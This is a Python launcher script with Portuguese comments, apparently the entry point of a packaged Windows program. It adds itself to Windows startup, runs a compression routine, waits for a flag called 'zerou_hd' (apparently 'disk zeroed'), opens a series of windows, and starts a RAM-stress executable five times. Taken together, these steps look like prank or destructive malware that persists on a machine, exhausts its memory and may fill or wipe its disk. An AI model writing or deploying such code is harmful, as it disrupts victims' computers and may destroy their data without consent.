import subprocess
import scripts.compress_decompress as compress_decompress
import scripts.tab_open as tab_open
import sys
import os
import threading

pasta = getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__)))

ram_stress = os.path.join(pasta, "ram_stress.exe")

# 1. Configurar inicialização do Windows
try:
    compress_decompress.iniciar_com_windows()
except Exception as erro:
    print(f"Erro ao configurar inicialização: {erro}")

# 2. Compactar primeiro
dados = compress_decompress.compactar()

# 3. Monitorar zerou_hd
def monitorar():
    while not compress_decompress.zerou_hd:
        threading.Event().wait(0.1)

    tab_open.abrir_janelas()

threading.Thread(target=monitorar, daemon=True).start()

# 4. Descompactar
compress_decompress.descompactar(dados)

# 5. Abrir os executáveis C
for i in range(5):
    subprocess.Popen([ram_stress])